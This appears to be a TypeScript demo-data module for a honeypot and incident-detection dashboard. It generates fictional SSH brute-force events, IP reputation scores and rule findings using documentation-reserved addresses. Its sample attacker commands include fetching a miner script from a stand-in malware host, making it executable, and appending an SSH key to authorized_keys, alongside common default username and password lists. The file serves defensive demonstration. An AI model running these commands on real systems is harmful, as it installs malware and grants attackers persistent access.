import type { AttackEvent, AttackSummary, AttackWindow, DetectionRule, IpReputation, RiskLevel, Severity, ValueCount } from '../src/api/types';
import { DAY, HOUR } from './watch';

/** The rules of the real Straja, read from the same files, so the demo never describes others. */
const FILES = import.meta.glob<string>('../../rules/*.yml', { query: '?raw', import: 'default', eager: true });
export const RULES: DetectionRule[] = Object.values(FILES).map((file) => {
  const value = (key: string) => new RegExp(`^${key}: *(.+?) *$`, 'm').exec(file)?.[1] ?? '';
  return {
    id: value('id'), title: value('title'), description: value('description'), mitre: value('mitre'),
    severity: value('severity').toUpperCase() as Severity, sendsMessage: value('notify') === 'true',
  };
});

/** Addresses reserved for documentation (RFC 5737): they belong to nobody. The same as in PracticeRun.java. */
const PROFILES = [
  { ip: '203.0.113.24', countryCode: 'NL', asn: 'AS64498', networkOwner: 'Example Hosting', abuse: 100, reports: 412, users: 96, malicious: 9, hoursAgo: 3 },
  { ip: '198.51.100.7', countryCode: 'BR', asn: 'AS64496', networkOwner: 'Example Telecom', abuse: 90, reports: 138, users: 41, malicious: 6, hoursAgo: 27 },
  { ip: '198.51.100.140', countryCode: 'VN', asn: 'AS64497', networkOwner: 'Example Mobile', abuse: 80, reports: 57, users: 22, malicious: 4, hoursAgo: 50 },
  { ip: '192.0.2.31', countryCode: 'DE', asn: 'AS64500', networkOwner: 'Example Server', abuse: 55, reports: 19, users: 8, malicious: 2, hoursAgo: 98 },
  { ip: '192.0.2.88', countryCode: 'US', asn: 'AS64499', networkOwner: 'Example Cloud', abuse: 20, reports: 3, users: 2, malicious: 0, hoursAgo: 170 },
];
const WEIGHT = { abuse: 60, virusTotal: 40 };
const ENGINES = 91;

const riskOf = (profile: (typeof PROFILES)[number]) => Math.round((profile.abuse * WEIGHT.abuse + profile.malicious * 10 * WEIGHT.virusTotal) / 100);
const levelOf = (score: number): RiskLevel => (score >= 75 ? 'HIGH' : score >= 25 ? 'MEDIUM' : 'LOW');

/** What the demo knows about addresses, newest lookup first. */
export function reputations(opened: number): IpReputation[] {
  return PROFILES.map((profile) => {
    const checkedAt = opened - profile.hoursAgo * HOUR;
    const riskScore = riskOf(profile);
    return {
      ip: profile.ip, countryCode: profile.countryCode, asn: profile.asn, networkOwner: profile.networkOwner,
      riskScore, riskLevel: levelOf(riskScore),
      checkedAt: new Date(checkedAt).toISOString(), expiresAt: new Date(checkedAt + 30 * DAY).toISOString(), cached: true,
      sources: [
        { source: 'ABUSEIPDB', status: 'OK', score: profile.abuse, weight: WEIGHT.abuse, contribution: (profile.abuse * WEIGHT.abuse) / 100, detail: `${profile.reports} abuse reports from ${profile.users} users in the last 90 days.` },
        { source: 'VIRUSTOTAL', status: 'OK', score: profile.malicious * 10, weight: WEIGHT.virusTotal, contribution: (profile.malicious * 10 * WEIGHT.virusTotal) / 100, detail: `${profile.malicious} of ${ENGINES} security engines call it malicious, 0 suspicious.` },
      ],
    };
  });
}

const USERNAMES = ['root', 'admin', 'user', 'test', 'ubuntu', 'pi', 'oracle', 'guest'];
const PASSWORDS = ['123456', 'admin', 'password', 'root', 'raspberry', '12345678', 'qwerty', 'letmein', '1234'];
const COMMANDS = ['uname -a', 'cat /proc/cpuinfo', 'cd /tmp', 'wget http://malware.example/miner.sh', 'chmod +x miner.sh', 'echo ssh-rsa AAAA >> ~/.ssh/authorized_keys'];
const pick = (values: string[]) => values[Math.floor(Math.random() * values.length)] ?? '';

/** The same made-up night as PracticeRun.java in incident-service, newest first. */
export function practiceEvents(now: number): AttackEvent[] {
  const events: Omit<AttackEvent, 'id'>[] = [];
  const add = (type: AttackEvent['type'], srcIp: string, secondsAgo: number, what: Partial<Pick<AttackEvent, 'username' | 'password' | 'command'>> = {}) =>
    events.push({ type, srcIp, username: null, password: null, command: null, sessionId: null, occurredAt: new Date(now - secondsAgo * 1000).toISOString(), ...what });

  for (let hour = 1; hour < 23; hour++) {
    const ago = hour * 3600 + Math.floor(Math.random() * 50) * 60;
    const ip = Math.random() < 0.5 ? '192.0.2.88' : '192.0.2.31';
    add('CONNECTION', ip, ago);
    for (let i = Math.floor(Math.random() * 4); i > 0; i--) add('LOGIN_FAILED', ip, ago - i, { username: pick(USERNAMES), password: pick(PASSWORDS) });
  }
  for (let i = 0; i < 40; i++) add('LOGIN_FAILED', '198.51.100.7', 1500 - i * 5, { username: 'root', password: pick(PASSWORDS) });
  USERNAMES.forEach((username, i) => add('LOGIN_FAILED', '198.51.100.140', 1100 - i * 20, { username, password: '123456' }));
  const intruder = '203.0.113.24';
  for (let i = 0; i < 12; i++) add('LOGIN_FAILED', intruder, 600 - i * 4, { username: 'pi', password: PASSWORDS[i % PASSWORDS.length] });
  add('LOGIN_SUCCEEDED', intruder, 540, { username: 'pi', password: 'raspberry' });
  COMMANDS.forEach((command, i) => add('COMMAND', intruder, 520 - i * 15, { command }));
  add('FILE_DOWNLOAD', intruder, 474, { command: 'http://malware.example/miner.sh' });
  return events.sort((a, b) => b.occurredAt.localeCompare(a.occurredAt)).map((event, i, all) => ({ ...event, id: all.length - i }));
}

/** What the rules find in that night, in the order in which incident-service opens the incidents. */
export const FINDINGS = [
  { rule: 'password-guessing', ip: '198.51.100.7', evidence: '40 times within 5 minutes' },
  { rule: 'many-usernames', ip: '198.51.100.140', evidence: '8 different usernames within 10 minutes' },
  { rule: 'break-in', ip: '203.0.113.24', evidence: 'Username: pi' },
  { rule: 'malware-download', ip: '203.0.113.24', evidence: `Command: ${COMMANDS[3]}` },
  { rule: 'password-guessing', ip: '203.0.113.24', evidence: '12 times within 5 minutes' },
  { rule: 'staying-in', ip: '203.0.113.24', evidence: `Command: ${COMMANDS[5]}` },
  { rule: 'known-attacker', ip: '198.51.100.7', evidence: 'Risk score 78 out of 100' },
  { rule: 'known-attacker', ip: '203.0.113.24', evidence: 'Risk score 96 out of 100' },
];

const WINDOWS: Record<AttackWindow, { length: number; bucket: number }> = {
  '24h': { length: DAY, bucket: HOUR }, '7d': { length: 7 * DAY, bucket: 6 * HOUR }, '30d': { length: 30 * DAY, bucket: DAY },
};
const TOP = 10;

function top(values: (string | null)[]): ValueCount[] {
  const counts = new Map<string, number>();
  for (const value of values) if (value !== null) counts.set(value, (counts.get(value) ?? 0) + 1);
  return [...counts].map(([value, count]) => ({ value, count })).sort((a, b) => b.count - a.count || a.value.localeCompare(b.value)).slice(0, TOP);
}

export function summarize(all: AttackEvent[], window: AttackWindow, now: number): AttackSummary {
  const { length, bucket } = WINDOWS[window];
  const buckets = length / bucket;
  const from = (Math.floor(now / bucket) + 1 - buckets) * bucket;
  const events = all.filter((event) => Date.parse(event.occurredAt) >= from);
  const timeline = Array.from({ length: buckets }, (_, i) => ({ at: new Date(from + i * bucket).toISOString(), events: 0 }));
  for (const event of events) {
    const point = timeline[Math.min(buckets - 1, Math.floor((Date.parse(event.occurredAt) - from) / bucket))];
    if (point) point.events++;
  }
  const attackers = top(events.map((event) => event.srcIp)).map(({ value: ip, count }) => {
    const profile = PROFILES.find((candidate) => candidate.ip === ip);
    return {
      ip, countryCode: profile?.countryCode ?? null, networkOwner: profile?.networkOwner ?? null,
      riskScore: profile ? riskOf(profile) : null, events: count,
      lastSeenAt: events.find((event) => event.srcIp === ip)?.occurredAt ?? new Date(now).toISOString(),
    };
  });
  const succeeded = events.filter((event) => event.type === 'LOGIN_SUCCEEDED').length;
  return {
    from: new Date(from).toISOString(), to: new Date(now).toISOString(), events: events.length, attackers: attackers.length,
    loginsTried: succeeded + events.filter((event) => event.type === 'LOGIN_FAILED').length, loginsSucceeded: succeeded,
    bucketSeconds: bucket / 1000, timeline, topAttackers: attackers,
    // Every made-up attacker comes from another country.
    topCountries: attackers.flatMap((a) => (a.countryCode ? [{ countryCode: a.countryCode, attackers: 1, events: a.events }] : [])),
    topUsernames: top(events.map((event) => event.username)), topPasswords: top(events.map((event) => event.password)),
    topCommands: top(events.filter((event) => event.type === 'COMMAND').map((event) => event.command)),
  };
}
